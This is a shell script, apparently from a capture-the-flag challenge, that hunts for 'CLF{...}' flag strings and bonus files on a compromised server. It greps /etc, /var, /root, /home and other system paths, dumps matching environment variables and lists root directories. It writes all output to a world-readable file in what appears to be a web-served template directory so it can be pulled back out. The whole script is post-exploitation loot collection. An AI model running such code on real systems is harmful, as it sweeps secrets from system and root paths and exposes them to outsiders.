#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clfZ.out
exec > $OUT 2>&1
chmod 644 $OUT
echo "RUN $(date +%s)"
echo "=== grep CLF{ /opt ==="
grep -rhE "CLF\{[^}]*\}" /opt/ 2>/dev/null | head -20
echo "=== grep CLF{ /etc /var /root /tmp ==="
grep -rhE "CLF\{[^}]*\}" /etc /var /root /tmp 2>/dev/null | head -20
echo "=== grep CLF{ in bin/log dirs ==="
grep -rhE "CLF\{[^}]*\}" /bin /sbin /usr /home 2>/dev/null | head -10
echo "=== env ==="
env | grep -iE "CLF|flag|bonus"
echo "=== files containing 'bonus' ==="
grep -rliE "bonus" /opt/out 2>/dev/null | head
echo "=== files containing ex1 ==="
grep -rliE "ex1_|ex1-" /opt/out/instance/server/default 2>/dev/null | head
echo "=== LS of /opt /home / ==="
ls -la / 2>&1
ls -la /opt 2>&1
ls -la /root 2>&1
